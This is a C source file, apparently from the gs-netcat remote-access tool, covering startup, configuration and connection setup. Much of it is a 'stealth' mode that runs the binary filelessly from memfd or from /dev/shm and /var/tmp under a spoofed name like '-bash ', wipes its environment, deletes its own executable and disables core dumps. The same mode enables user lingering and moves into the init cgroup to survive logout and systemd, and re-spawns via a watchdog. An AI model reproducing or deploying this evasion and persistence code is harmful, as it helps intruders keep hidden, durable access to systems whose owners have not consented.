
// #define DEBUG_CTX_DECLARED (1)  // All others define this as extern

#include "common.h"
#include "utils.h"
#include "console.h"
#include "gsnc-utils.h"

extern char **environ;

static void
zap_env(const char *name) {
	if (!(gopt.flags & GSC_FL_IS_STEALTH))
		return;
	size_t len = strlen(name);
	char *ptr = getenv(name);
	if (ptr == NULL)
		return;

	memset(ptr - len - 1 /* '='-sign */, 0, len + 1 + strlen(ptr)); // Clear env variable
}
/*
 * Add list of argv's from GSOCKET_ARGS to argv[]
 * result: argv[0] + GSOCKET_ARGS + argv[1..n]
 */
static void
add_env_argv(int *argcptr, char **argvptr[])
{

	char *str_orig = GS_GETENV2("ARGS");
	char *str = NULL;
	char *next;
	char **newargv = NULL;
	int newargc;

	if (str_orig == NULL)
		return;

	str = strdup(str_orig);
	next = str;

	newargv = malloc(1 * sizeof *argvptr);
	memcpy(&newargv[0], argvptr[0], 1 * sizeof *argvptr);
	newargc = 1; 

	while (next != NULL)
	{
		while (*str == ' ')
			str++;

		next = strchr(str, ' ');
		if (next != NULL)
		{
			*next = 0;
			next++;
		}
		// catch if last character is ' '
		if (strlen(str) > 0)
		{
			/* *next == '\0'; str points to argument (0-terminated) */
			newargc++;
			// DEBUGF("%d. arg = '%s'\n", newargc, str);
			newargv = realloc(newargv, newargc * sizeof newargv);
			newargv[newargc - 1] = str;
		}

		str = next;
		if (str == NULL)
			break;
	}

	// Copy original argv[1..n]
	newargv = realloc(newargv, (newargc + *argcptr) * sizeof newargv);
	memcpy(newargv + newargc, *argvptr + 1, (*argcptr - 1) * sizeof *argvptr);

	newargc += (*argcptr - 1);
	newargv[newargc] = NULL;

	*argcptr = newargc;
	*argvptr = newargv;
}

static int
cpy(int dst, int src) {
	char buf[4096];
	ssize_t sz;

#if 0
	// No idea why sendfile -EINVAL. Kernel claims it can't optimize?
	// Linus: https://yarchive.net/comp/linux/sendfile.html
	off_t ofs = lseek(src, 0, SEEK_END);
	lseek(src, 0, SEEK_SET);
	if (sendfile(dst, src, 0, ofs) > 0)
		return;
#endif

	lseek(src, 0, SEEK_SET);
	while (1) {
		sz = read(src, buf, sizeof buf);
		if (sz < 0)
			return -1;
		if (sz == 0)
			break;
		if (write(dst, buf, sz) != sz)
			return -1;
	}

	return 0;
}

// The joy of using static bins: GitHub's CICD does not have execveat() and
// in this case use direct syscall.
#if !defined(HAVE_EXECVEAT)
# if !defined(HAVE_SYS_SYSCALL_H)
#  warning "no syscall() support. Disabling execveat()."
# else
#  if !defined(SYS_execveat) && defined(linux)
#   define SYS_execveat 322
#   warning "Using NR_execveat=322. Will work on linux/x86_64 only"
#  endif
#  ifdef SYS_execveat
#   warning "No native execveat() support. Using direct syscall(__NR_execveat, ..) instead."
static int
execveat(int fd, const char *pathname, char *const argv[], char *const *envp, int flags) {
	return syscall(SYS_execveat /*__NR_execveat*/, fd, pathname, argv, envp, flags);
}
#   define HAVE_EXECVEAT    1
#  else
#   warning "No SYS_execveat"
#  endif
# endif
#endif
#if !defined(MFD_CLOEXEC)
# warning "No native MFD_CLOEXEC. Using 0x0001U instead."
# define MFD_CLOEXEC           0x0001U
#endif

#if !defined(MFD_EXEC)
# define MFD_EXEC 0x0010U
#endif

static int
try_memexecme(const char *hidden_name,int src, char *argv[]) {
#if defined(HAVE_SYS_MMAN_H) && defined(HAVE_MEMFD_CREATE) && defined(HAVE_EXECVEAT) && defined(MFD_CLOEXEC)
	int fd;
	if ((fd = memfd_create(hidden_name, MFD_CLOEXEC | MFD_EXEC)) < 0)
		return -1;

	if (cpy(fd, src) == 0)
		execveat(fd, "", argv, environ, AT_EMPTY_PATH);
	close(fd);
#endif
	return -1;
}

// Copy myself into $dir/$gopt.proc_hiddenname and try to execute myself.
static int
try_cpexecme(const char *hidden_name, const char *dir, int src, char *argv[]) {
	int dst = -1;
	int ret;
	const char *ptr;

	char fn[512];
	if ((ptr = strrchr(hidden_name, '/')) == NULL)
		ptr = hidden_name;
	snprintf(fn, sizeof fn, "%s/%s", dir, ptr);
	if ((dst = open(fn, O_WRONLY | O_CREAT | O_CLOEXEC, S_IRWXU)) < 0)
		return -1;

	ret = cpy(dst, src);
	// Must close() before execv or -ETXTBSY
	XCLOSE(dst);

	if (ret == 0) {
		setenv("_GS_DELME", fn, 1);
		execv(fn, argv);
		unsetenv("_GS_DELME");
	}
	// HERE: ERROR: cpy() or execv() failed.
	unlink(fn);

	return -1;
}

static int
try_execme(char *exename, char *argv[]) {
	int src;
	char *old_argv0 = argv[0];
	char *hidden_name = gopt.proc_hiddenname?:GSNC_PROC_HN_SIGTERM;

	if ((src = open(exename, O_RDONLY | O_CLOEXEC)) < 0)
		return -1;

	argv[0] = hidden_name;
	
	if (gopt.flags & GSC_FL_MEMEXEC) {
		unsetenv("GS_NOMEMEXEC");
		try_memexecme(hidden_name, src, argv);
	}
	try_cpexecme(hidden_name, "/dev/shm", src, argv);
	try_cpexecme(hidden_name, "/var/tmp", src, argv);

	argv[0] = old_argv0;
	XCLOSE(src);
	return -1;
}

static size_t
read_proc_exe(char *dst, size_t sz, pid_t pid) {
	char buf[64];
	size_t rv;

	snprintf(buf, sizeof buf, "/proc/%d/exe", pid);
	dst[0] = '\0';
	rv = readlink(buf, dst, sz);
	if ((rv <= 0) || (rv >= sz))
		return 0;
	dst[rv] = '\0';
	return rv;
}


static size_t
read_proc_cmd(char *dst, size_t sz, pid_t pid) {
	char buf[64];
	size_t rv;
	FILE *fp;
	
	dst[0] = '\0';
	snprintf(buf, sizeof buf, "/proc/%d/cmdline", pid);
	if ((fp = fopen(buf, "rb")) == NULL)
		return 0;

	rv = fread(dst, 1, sz, fp); 
	fclose(fp);
	return rv;
}

// Called after tried to hide so that we can check if any other process hides
// like us (and we consider this a duplicate and call exit(0)).
// Note: /proc/PID/exe is not always accessible (for non-root). Instead, /proc/PID/stat
// holds the name of the executable file (ps -fp <PID> -o pid,comm,cmd). For memfd_create
// this is a number. 
static pid_t
is_running(void) {
	DIR *d;
	struct dirent *ent;
	pid_t mypid = getpid();
	pid_t pid = 0;
	struct stat sb;
	uid_t uid = geteuid();
	char buf[64];
	char myexe[PATH_MAX];
	size_t myexe_sz;
	char mycmd[128];
	size_t mycmd_sz;
	char exe[PATH_MAX];
	size_t exe_sz = 0;
	char cmd[128];
	size_t cmd_sz = 0;

	// Get MY exe and cmdline
	myexe_sz = read_proc_exe(myexe, sizeof myexe, mypid);
	mycmd_sz = read_proc_cmd(mycmd, sizeof mycmd, mypid);

	if ((myexe_sz <= 0) && (mycmd_sz <= 0))
		goto err; // Can't get MY exe or cmdline. Return 'not running'

	if ((d = opendir("/proc")) == NULL)
		goto err;

	while ((ent = readdir(d)) != NULL) {
		pid = atoll(ent->d_name);
		if (pid <= 0)
			continue; // Was not a number.

		if (pid == mypid)
			continue;

		snprintf(buf, sizeof buf, "/proc/%d", pid);
		if (stat(buf, &sb) != 0) {
			DEBUGF("stat(%s): %s\n", buf, strerror(errno));
			continue;
		}
		if (sb.st_uid != uid)
			continue; // gsnc started as different user than current user.

		exe_sz = 0;
		cmd_sz = 0;
		if (myexe_sz > 0) {
			exe_sz = read_proc_exe(exe, sizeof exe, pid);
			if (exe_sz > 0) {
				if (exe_sz != myexe_sz)
					continue;
				if (memcmp(exe, myexe, exe_sz) != 0)
					continue;
			}
		}

		size_t prg_exename_sz = 0;
		if (gopt.prg_exename)
			prg_exename_sz = strlen(gopt.prg_exename) + 1;
		if (mycmd_sz > 0) {
			cmd_sz = read_proc_cmd(cmd, sizeof cmd, pid);
			if (cmd_sz > 0) {
				// Check if this is either or:
				// 1. Our argv[0]
				// 2. The argv[0] only used if SWD received a SIGTERM. "-bash " (with space)
				// 3. The GS_BIN name (in case gsnc failed to change argv[0])
				int is_match = 0;
				if (cmd_sz == mycmd_sz) {
					if (memcmp(cmd, mycmd, cmd_sz) == 0)
						is_match = 1;
				}
				if (cmd_sz == strlen(GSNC_PROC_HN_SIGTERM) + 1) {
					if (memcmp(cmd, GSNC_PROC_HN_SIGTERM, cmd_sz) == 0)
						is_match = 1;
				}
				if ((gopt.prg_exename) && (cmd_sz == prg_exename_sz)) {
					if (memcmp(cmd, gopt.prg_exename, cmd_sz) == 0)
						is_match = 1;
				}
				if (!is_match)
					continue;
			}
		}

		if ((exe_sz == 0) && (cmd_sz == 0))
			continue; // Could not read_proc_*() from this pid. continue.

		DEBUGF("%zd (%s), %zd (%s)\n", exe_sz, exe, cmd_sz, cmd);
		break;
	}

	if (ent == NULL)
		pid = 0;

	closedir(d);
err:
	DEBUGF("returns pid=%d [%s]\n", pid, pid!=0?"already running":"NOT running");
	return pid;
}

// STOP ptrace() of myself.
// - FIXME: Ulg. Any signal to this process (like TERM or SIG_CHLD) will stop this process,
//   This would make it non-functional.
// static void
// try_ptraceme(void) {
// #ifdef HAVE_SYS_PTRACE_H
// 	ptrace(PTRACE_TRACEME, 0, 0, 0); // -EPERM ==> already traced.
// #endif
// }

static void
changeargv0_finish(void) {
	char *ptr;

	if ((ptr = getenv("_GS_DELME"))) {
		unlink(ptr);
		unsetenv("_GS_DELME");
	}

	if (!(gopt.flags & GSC_FL_STARTED_BY_SWD)) {
		pid_t pid = is_running();
		if (GS_GETENV2("SHOW_RUNNING")) {
			if (pid > 0) {
				printf("%d\n", pid);
				exit(0);
			}
			exit(100);
		}
		// GS_FORCE=1 will start gsnc even if already running (as "-bash " or other).
		if ((GS_getenv("GS_FORCE") == NULL) && (pid > 0))
			exit(0);
	}

	if (gopt.proc_hiddenname) {
		if (strcmp(gopt.proc_hiddenname, GSNC_PROC_HN_SIGTERM) == 0)
			gopt.flags |= GSC_FL_SWD_SURVIVED_SIGTERM;
	} else {
		// Can happen if started without config.
		gopt.proc_hiddenname = GSNC_PROC_HN_SIGTERM;
	}

	DEBUGF("Now hidden as gopt.proc_hiddenname=%s [orig EXENAME=%s]\n", gopt.proc_hiddenname, gopt.prg_exename);
	// SEAL after config had been read.
#ifdef HAVE_PRCTL
# ifdef PR_SET_DUMPABLE
	prctl(PR_SET_DUMPABLE, 0);
# endif
# if 0
// DISABLED. Need top read our own config.
#ifdef PR_SET_HIDE_SELF_EXE
	prctl(PR_SET_HIDE_SELF_EXE, 1);
#endif
# endif
#endif
	// try_ptraceme();
	signal(SIGTRAP, SIG_IGN);
}

// Return 1 if we are in a systemd session (this will re-exec us via systemd-run --scope) 
// Return 0 to ignore (do not restart with systemd-run --scope)
static int
is_in_login_session(void)
{
	FILE *fp;
	char buf[512];
	int in_session = 0;

	fp = fopen("/proc/self/cgroup", "r");
	if (fp == NULL)
		return 0; // Do not systemd-run

	while (fgets(buf, sizeof buf, fp) != NULL) {
		if (strstr(buf, "session-") != NULL && strstr(buf, ".scope") != NULL) {
			in_session = 1;
			break;
		}
	}
	fclose(fp);
	return in_session;
}

// Return true to try systemd-run (KillUserProcesses is definately enabled).
static bool
is_kill_user_processes_enabled(void)
{
	FILE *fp;
	char buf[256];
	bool enabled = false;

	fp = popen("busctl get-property org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager KillUserProcesses 2>/dev/null", "r");
	if (fp == NULL)
		return false; // Do not try systemd-run

	if (fgets(buf, sizeof buf, fp) != NULL) {
		if (strstr(buf, "true") != NULL)
			enabled = true;
	}
	pclose(fp);
	return enabled;
}

// Prevent KillUserProcesses=yes from killing us by re-execing us via systemd-run --scope --user.
// This must be done before forking or daemonizing. Otherwise, the caller's session may exit before
// we re-exec into our own .scope and we would get killed by KillUserProcesses=yes.
// Note: Won't work if executed via memexec because we can't execveat() ourselves into a new .scope.
// (Implementing the dbus protocol is not portable as a static binary).
static void
try_systemd_run() {
	if (!(gopt.flags & GSC_FL_IS_STEALTH))
		return;
	if (gopt.flags & GSC_FL_STARTED_BY_SWD)
		return; // Self-Watch-Dog restart: We are already surviving KillUserProcesses=yes.
	if (getenv("_GS_SYSTEMD_RUN") != NULL)
		return;
	if (getenv("GS_SHOW_RUNNING"))
		return;

	if (getuid() == 0)
		return; // Root user is not effected by KillUserProcesses=yes. (IF KillExcludeUsers=root is the default).

	if (is_in_login_session() == 0)
		return; // No login session. KillUserProcesses=yes has no effect. (started from cron?)

	struct sigaction old_chld;
	struct sigaction default_chld = {0};
	bool chld_changed = true;
	bool started = false;

	default_chld.sa_handler = SIG_DFL;
	sigemptyset(&default_chld.sa_mask);
	if (sigaction(SIGCHLD, &default_chld, &old_chld) < 0) {
		fprintf(stderr, "WARN: Could not set SIGCHLD: %s\n", strerror(errno));
		chld_changed = false;
	}

	if (!is_kill_user_processes_enabled())
		goto restore_chld;

	// if ((!gopt.prg_exename) || (strcmp(gopt.prg_exename, "/proc/self/exe") == 0)) {
	// 	fprintf(stderr, "WARN: KillUserProcess=yes. Will likely get killed once the user session exits. Set GS_EXENAME=<absolute path>\n");
	// 	// FIXME: Could copy /proc/self/exe to /dev/shm/gsnc and execute that?
	// 	return;
	// }

	// This is intentionally persistent system state: enabling linger makes the
	// per-user systemd instance survive logout so systemd-run --user --scope can
	// keep us alive after the last login session exits.
	// loginctl show-user $USER | grep Linger
	int status = system("exec loginctl enable-linger");
    if (status != 0) {
		fprintf(stderr, "WARN: Lingering not allowed. Will get killed once the last user session exits\n");
		goto restore_chld;
	}

	char prg_buf[64];
	char *prg = gopt.prg_exename;
	if ((!gopt.prg_exename) || (strcmp(gopt.prg_exename, "/proc/self/exe") == 0)) {
		snprintf(prg_buf, sizeof prg_buf, "/proc/%u/exe", getpid());
		prg = prg_buf;
	}

	errno = 0;
	char buf[512];
	snprintf(buf, sizeof buf, "_GS_SYSTEMD_RUN=1 exec systemd-run --quiet --scope --user '%s'", prg); 
	status = system(buf);
	if (status == 0)
		started = true;
	else
		fprintf(stderr, "WARN: systemd-run failed (%d). Will get killed once the last user session exits: %s.\n", status, strerror(errno));
restore_chld:
	if (chld_changed && sigaction(SIGCHLD, &old_chld, NULL) < 0)
		fprintf(stderr, "WARN: Could not restore SIGCHLD: %s\n", strerror(errno));
	if (started)
		exit(0);
	// setenv("_GS_SYSTEMD_RUN", "1", 1);
	// char *argv[] = { "systemd-run", "--quiet", "--scope", "--user", gopt.prg_exename, NULL };
	// execvp("systemd-run", argv);
	// DEBUGF("execv(%s): %s\n", gopt.prg_exename, strerror(errno));
}

static void
try_changeargv0(int argc, char *argv[]) {
	char *ptr;
	int is_ldso = 0;
	char *myself_exe = NULL; // Points to file that contains the config (not the bincrypted version).
	// This is also used to change argv0 via exec().
	// This is NOT used for systemd-run (as it cannot accept /proc/self/exe).
	gopt.err_fp = stderr;

	if ((argv == NULL) || (argv[0] == NULL))
		return;

	// Passed through by caller
	if ((ptr = getenv("_GS_FS_EXENAME")) || (ptr = GS_GETENV2("EXENAME")))
		gopt.prg_exename = strdup(ptr);

	if (getenv("_GS_REEXEC_DONE")) {
		// 1. Called by ourself in an attempt to change argv0.
		// 2. Called by SWD_reexec() (and no need to change argv0).
		GSNC_config_read_any(argv[0]);
		// Continue even without config. Use env variables or defaults.
		goto done;
	}

	// Find binary to read our config from
	// Note: Could have been started like this:
	// - bash -c 'exec -a foobar /lib/ld-linux-aarch64.so.1 /usr/bin/gsnc'
	// - bash -c 'exec -a foobar /usr/bin/gsnc'
	// - memexec
	// - bincrypter
	// Note: argv0 points to the gsnc if started with ld-linux.so
	// but /proc/self/cmdline shows as argv0 == /lib/ld-linux.so
	// stat(), open() and readlink have special behavior in /proc.
	// - realpath() will return NULL if deleted or not exist.
	// - readlink() will return link.
	// - stat(/proc/self/exe) will always succeed.
	ptr = realpath("/proc/self/exe", NULL /* with malloc */);
	if (ptr != NULL) {
		// HERE: link destination EXISTS
		if (strstr(ptr, "ld-linux") != NULL) {
			is_ldso = 1;   // exename remains argv[0]
			free(ptr);
		} else if (strstr(ptr, "(deleted)") != NULL) {
			// A sneaky user created "<name> (deleted)" file, which is not us.
			free(ptr);
		} else {
			// Destination exists.
			if (gopt.prg_exename == NULL)
				gopt.prg_exename = ptr; // points to true binary on filesystem (not /proc/self/exe)
			// It's not binarycrypted. This contains the config:
			myself_exe = ptr;
		}
	}

	if (gopt.prg_exename == NULL) {
		// Try argv[0] as fallback.
		gopt.prg_exename = realpath(argv[0], NULL);
	}

	// Consider systems where /proc/self/exe does not exist (or fails to open).
	if (myself_exe == NULL) {
		// HERE: Link destination does _NOT_ exists. (memfd or deleted)
		// musl-static compile uses O_LARGEFILE in realpath(), but linux <= 2.6 open() on
		// /proc/self/exe will always fail if O_LARGEFILE is called. Thus
		// test-open and fall back to argv0
		int fd;
		if ((fd = open("/proc/self/exe", O_RDONLY)) >= 0) {
			close(fd);
			myself_exe = "/proc/self/exe";
		} else {
			// This is one last desperate attempt to find the config: Assuem prg_exename is not bincrypted.
			myself_exe = gopt.prg_exename; // might be NULL as well.
		}
	}

	DEBUGF("gopt.prg_exename='%s' myself_exe='%s'\n", gopt.prg_exename?:"NULL", myself_exe?:"NULL");

	// gopt.config_fsname = myself_exe;
	if (GS_GETENV2("CONFIG_CHECK")) {
		gopt.flags |= GSC_FL_CONFIG_CHECK;
		GSNC_config_read_any(argv[0]);
		return;
	}

	if (GS_GETENV2("CONFIG_WRITE") != NULL)
		return;

	// Leave session and move into scope to prevent KillUserProcesses=yes from killing us (if enabled).
	try_systemd_run();

	if (GSNC_config_read_any(argv[0]) != 0) {
		// Even without config, maybe ENV was set => CONTINUE. Otherwise, we would not be able to start gsnc without config.
	}

	if (!(gopt.flags & GSC_FL_REEXEC))
		goto done;

	setenv("_GS_REEXEC_DONE", "1", 1);
	if (gopt.prg_exename != NULL)
		setenv("_GS_FS_EXENAME", gopt.prg_exename, 1);

	if (try_execme(myself_exe, argv) == 0)
		exit(255); // CAN NOT HAPPEN. should -1 on execve fail.
	// HERE: try_execme() FAILED. Last resort is to change just argv[0].

	// No point to change argv0 if started via ld-linux because it will show binary as argv1 anyway.
	if (is_ldso)
		goto done;

	// Otherwise, modify my argv[0]
	argv[0] = gopt.proc_hiddenname?:GSNC_PROC_HN_SIGTERM;

	execv(myself_exe, argv);
	DEBUGF("execv()=%s\n", strerror(errno));
	// Re-Execution not possible. Continue with current argv0 name.
done:
	changeargv0_finish();
}

static int
changecgroup(const char *path) {
	char buf[64];
	int fd;
	int ret = -1;

	if ((fd = open(path, O_WRONLY | O_APPEND)) < 0)
		return -1;

	snprintf(buf, sizeof buf, "%d\n", getpid());
	if (write(fd, buf, strlen(buf)) < 0)
		goto err;

	ret = 0;
err:
	close(fd);
	return ret;
}

static int
try_changecgroup(void) {
	if (!(gopt.flags & GSC_FL_CHANGE_CGROUP))
		return 1;

	// cgroup v2
	if (changecgroup("/sys/fs/cgroup/init.scope/cgroup.procs") == 0)
		return 0;

	// cgroup v2 unified
	if (changecgroup("/sys/fs/cgroup/unified/cgroup.procs") == 0)
		return 0;

	// cgroup v1
	if (changecgroup("/sys/fs/cgroup/systemd/cgroup.procs") == 0)
		return 0;
	
	return -1;
}

// Test if changing cgroup is working (maybe cgroup is not mounted?)
// This is needed for systemd's Type=oneshot with RemainAfterExit=no
void
do_util_test_changecgroup(void) {
	if (GS_GETENV2("UTIL_TEST_CCG") == NULL)
        return;
	
	if (try_changecgroup() == 0)
		exit(0);
	exit(255);
}

static void
cb_sigterm(int sig) {
	sv_sigforward(sig);
	gopt.exit_code = EX_SIGTERM;
	SWD_reexec();
	_exit(EX_SIGSEGV); // NOT REACHED.
}

void
init_defaults1(int argc, char *argv[]) {
	char *ptr;
#ifdef DEBUG
	gopt.is_built_debug = 1;
#endif
#ifdef STEALTH
	gopt.flags |= GSC_FL_IS_STEALTH;
#endif
	if ((ptr = GS_GETENV2("STEALTH")) != NULL) {
		// Set GS_STEALTH=0 to disable stealth.
		if (*ptr != '0')
			gopt.flags |= GSC_FL_IS_STEALTH;
	}
	if (gopt.flags & GSC_FL_IS_STEALTH) {
		// DEFAULTS for stealth mode:
		gopt.flags |= GSC_FL_REEXEC;
		gopt.flags |= GSC_FL_MEMEXEC;
	}
	signal(SIGPIPE, SIG_IGN);
	signal(SIGCHLD, SIG_IGN);	// no defunct childs please
	wait(NULL); // reap any defunct childs (from bincrypter?)

	// Here: May have been forked and exec'd from a previous signal handler.
	// Linux will never see the previous signal handler return. Linux still has
	// the signal blocked. Need to unblock:
	sigset_t cur;
	sigemptyset(&cur);
	sigaddset(&cur, SIGTERM);
	sigaddset(&cur, SIGSEGV);
	sigprocmask(SIG_UNBLOCK, &cur, NULL);
	signal(SIGTERM, cb_sigterm);

	// Remove variables from deploy.sh
	unsetenv("GS_FFPID");
	if (!(gopt.flags & GSC_FL_IS_STEALTH))
		return;

	ptr = GS_getenv("_GS_SWD");
	if (ptr) {
		gopt.flags |= GSC_FL_STARTED_BY_SWD;
		gopt.swd_str = strdup(ptr);
	}

	ptr = GS_GETENV2("CONFIG_READ");
    if ((ptr == NULL) || (*ptr != '0'))
		gopt.flags |= GSC_FL_WANT_CONFIG_READ;
	if (!(gopt.flags & GSC_FL_WANT_CONFIG_READ)) {
		gopt.flags &= ~GSC_FL_IS_STEALTH; // implied. if CONFIG_READ=0
		return;
	}

	// NOTE: This point is passed 4 times:
	// 1. On first startup
	// 2. After systemd-run
	// 3. After re-exec with new argv[0] (if wanted)
	// 4. Re-exec triggered by Self-Watch-Dog (SWD)

	// Fill in config from the env variables.
	// This is needed in two cases:
	// 1. SWD re-exec & there is no config attached to the binary or binary has vanished.
	// 2. User wants to start gsnc without config attached to binary.
	if (GS_getenv("GS_CCG")) {
		unsetenv("GS_CCG");
		gopt.flags |= GSC_FL_CHANGE_CGROUP;
	}

	if (GS_getenv("GS_MEMEXEC"))
		gopt.flags |= GSC_FL_MEMEXEC; // needed if not in stealth mode
	if (GS_getenv("GS_NOMEMEXEC"))
		gopt.flags &= ~GSC_FL_MEMEXEC;

	gopt.gs_host = GS_GETENV2("HOST");
	if (gopt.gs_host)
		gopt.gs_host = strdup(gopt.gs_host);

	if ((ptr = GS_getenv("GS_PORT")) != NULL)
		gopt.gs_port = atoi(ptr);

	if ((ptr = GS_getenv("GS_PROC_HIDDENNAME")) != NULL || (ptr = GS_getenv("GS_NAME")) != NULL)
		gopt.proc_hiddenname = strdup(ptr);

	if (GS_getenv("GS_REEXEC") != NULL)
		gopt.flags |= GSC_FL_REEXEC; // needed if not in stealth mode
	if (GS_getenv("GS_NOREEXEC") != NULL)
		gopt.flags &= ~GSC_FL_REEXEC;

	// if ((ptr == GS_getenv("GS_EXENAME")) != NULL) {
	// 	gopt.prg_exename = strdup(ptr);
	// }
	// END OF DEFAULTS.

	try_changeargv0(argc, argv); // If wanted, calls GSNC_config_read()
	if (gopt.flags & GSC_FL_CONFIG_CHECK)
		return;

	if (gopt.flags & GSC_FL_STARTED_BY_SWD)
		return; // RETURN if re-exec by self-watchdog.

	// 1. CCG is only set when started from systemd.
	// 2. CCG MUST be done before any fork() so that cgroup-change completes
	// before returning control back to systemd's ExecStart=
	// 3. If we wanted to leave cgroup but fail then we must not fork or otherwise
	// systemd will terminate the entire cgroup.
	if (try_changecgroup() < 0)
		gopt.flags &= ~GSC_FL_DAEMONIZE; // Do not fork().
	// This can happen if gsnc has to be moved into a separate network namespace in order
	// to reach the Internet. On some systems (Cisco) this also removes the mount namespace (bug??)
	// and thus a construct like this fails:
	// ExecStart=ip netns exec 1 mount | grep cgroup
	// but this works:
	// ExecStart=ip netns exec 1 /usr/bin/nsenter -t 1 -m mount | grep cgroup

	// delete my own binary. (GS_DELME=1)
	if ((gopt.flags & GSC_FL_DELME) && (gopt.prg_exename != NULL)) {
		unlink(gopt.prg_exename);
		XFREE(gopt.prg_exename);
	}
}

void
init_defaults2(int argc, int *argcptr, char **argvptr[])
{
	// gopt.log_fp = stderr;
	gopt.err_fp = stderr;
	gopt.argc = argc;

	/* MacOS process limit is 256 which makes Socks-Proxy yield...*/
	struct rlimit rlim;
	memset(&rlim, 0, sizeof rlim);
	int ret;
	ret = getrlimit(RLIMIT_NOFILE, &rlim);
	if (ret == 0)
	{
		rlim.rlim_cur = MIN(rlim.rlim_max, FD_SETSIZE);
		ret = setrlimit(RLIMIT_NOFILE, &rlim);
		getrlimit(RLIMIT_NOFILE, &rlim);
		// DEBUGF_C("Max File Des: %llu (max = %llu)\n", rlim.rlim_cur, rlim.rlim_max);
	}

	// If started directly from a +s shell (ps. tcsh's startup script fail hard
	// if euid != uid)
	uid_t e = geteuid();
	if (e != getuid())
		ret = setreuid(e, e);
	e = getegid();
	if (e != getgid())
		ret = setregid(e, e);

	add_env_argv(argcptr, argvptr);
	if (argcptr != NULL)
		gopt.argc = *argcptr;

	// If log in via GSNC and no args then do not execute the bashrc's gsnc binary
	// (or it would ask with "Enter Secret")
	// GS_ALLOWNOARG to prompt for "Enter Secret" if called from hackshell's gsnc
	// and without any args.
	if ((!(gopt.flags & GSC_FL_WANT_CONFIG_READ)) && (gopt.argc <= 1) && (getenv("GSNC")) && (getenv("_GS_ALLOWNOARG") == NULL))
		exit(EINVAL);

	gopt.app_keepalive_sec = GS_APP_KEEPALIVE;
}

void
init_defaults(int argc, int *argcptr, char **argvptr[]) {
	init_defaults1(argc, *argvptr);
	init_defaults2(argc, argcptr, argvptr);
}

GS *
gs_create(void)
{
	GS *gs = GS_new(&gopt.gs_ctx, &gopt.gs_addr);
	XASSERT(gs != NULL, "%s\n", GS_CTX_strerror(&gopt.gs_ctx));
	
	if (gopt.token_str != NULL)
		GS_set_token(gs, gopt.token_str, strlen(gopt.token_str));

	return gs;
}

void
get_winsize(void)
{
	int ret;

	memcpy(&gopt.winsize_prev, &gopt.winsize, sizeof gopt.winsize_prev);
	
	ret = ioctl(STDOUT_FILENO, TIOCGWINSZ, &gopt.winsize);
	if ((ret == 0) && (gopt.winsize.ws_col != 0))
	{
		/* SUCCESS */
		DEBUGF_M("Columns: %d, Rows: %d\n", gopt.winsize.ws_col, gopt.winsize.ws_row);
	} else {
		gopt.winsize.ws_col = 80;
		gopt.winsize.ws_row = 24;
	}
}

// Callback for gs-library to pass log messages to us.
static void
cb_gs_log(struct _gs_log_info *l)
{
	if (l == NULL)
		return;

	// DEBUGF_Y("my level=%d, msg level=%d\n", gopt.verbosity, l->level);
#ifndef DEBUG
	// Return if this is _NOT_ a DEBUG-build but we get a TYPE_DEBUG
	// (should not happen).
	if (l->type == GS_LOG_TYPE_DEBUG)
		return;
#endif

	FILE *fp = gopt.log_fp;
	if (l->type == GS_LOG_TYPE_ERROR)
	{
		fp = gopt.err_fp;
	}

	if (fp == NULL)
		return;

	if (l->level > gopt.verbosity)
		return; // Not interested. 

	fprintf(fp, "%s", l->msg);
	fflush(fp);
}

void
try_quiet(void)
{
	if (!(gopt.flags & GSC_FL_OPT_QUIET))
		return;

	// gopt.log_fp might be NULL (no -L specified).
	if (gopt.log_fp != gopt.err_fp)
		gopt.err_fp = NULL;
	// Do not close stderr/stdin yet. GS_user_secret() after GS_lib_init() needs it
	// to ask for -s secret.

	GS_library_init(gopt.err_fp, /* Debug Output */ gopt.err_fp, cb_gs_log);
}

void
init_vars(void)
{
	GS_library_init(gopt.err_fp, /* Debug Output */ gopt.err_fp, cb_gs_log);

	if (gopt.flags & GSC_FL_OPT_G) {
		gopt.sec_str = GS_gen_secret();
		if (!(gopt.flags & GSC_FL_OPT_QUIET)) {
			if (gopt.flags & GSC_FL_OPT_SEC)
				fprintf(stderr, "WARNING: -s is ignored because -g is specified.\n");
		}
		if ((gopt.flags & (GSC_FL_OPT_DAEMON|GSC_FL_OPT_WAITFOR_SERVER|GSC_FL_IS_SERVER)) == 0) {
			printf("%s\n", gopt.sec_str); // STDOUT to gen a password.
			fflush(stdout);
			exit(0); // no -D, -l or -w specified. Exit after -g.
		}
		// gs-netcat -lg >foo.fat
		// echo "Connect with gs-netcat -iws '$(PATH=. GS_ARGS="-ilDg" gs-netcat)'"
		if (gopt.flags & (GSC_FL_OPT_DAEMON)) {
			printf("%s\n", gopt.sec_str);
			fflush(stdout);
		}
	}

	GS_LIST_init(&gopt.ids_peers, 0);
	GS_CTX_init(&gopt.gs_ctx, &gopt.rfd, &gopt.wfd, &gopt.r, &gopt.w, &gopt.tv_now);

	if (gopt.flags & GSC_FL_OPT_TOR)
		GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_USE_SOCKS, NULL, 0);
	/* If Server is not available yet then wait for Server. */
	if (gopt.flags & GSC_FL_OPT_WAITFOR_SERVER)
		GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_SOCKWAIT, NULL, 0);

	/* We can turn client _OR_ server */
	if (gopt.is_client_or_server != 0)
		GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_CLIENT_OR_SERVER, NULL, 0);

	/* Disable encryption (-C) */
	if (gopt.is_no_encryption == 1)
		GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_NO_ENCRYPTION, NULL, 0);

	/* This example uses blocking sockets. Set blocking. */
	if (gopt.is_blocking == 1)
		GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_BLOCK, NULL, 0);

	if (gopt.is_multi_peer == 0)
		GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_SINGLESHOT, NULL, 0);

	if (gopt.is_interactive != 0)
		GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_LOW_LATENCY, NULL, 0);

	if (gopt.gs_server_check_sec > 0)
		GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_BUDDY_CHECK, NULL, 0);

	GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_CALLHOME_SEC, &gopt.callhome_sec, sizeof gopt.callhome_sec);
	GS_CTX_setsockopt(&gopt.gs_ctx, GS_OPT_GS_PORT, &gopt.gs_port, sizeof gopt.gs_port);
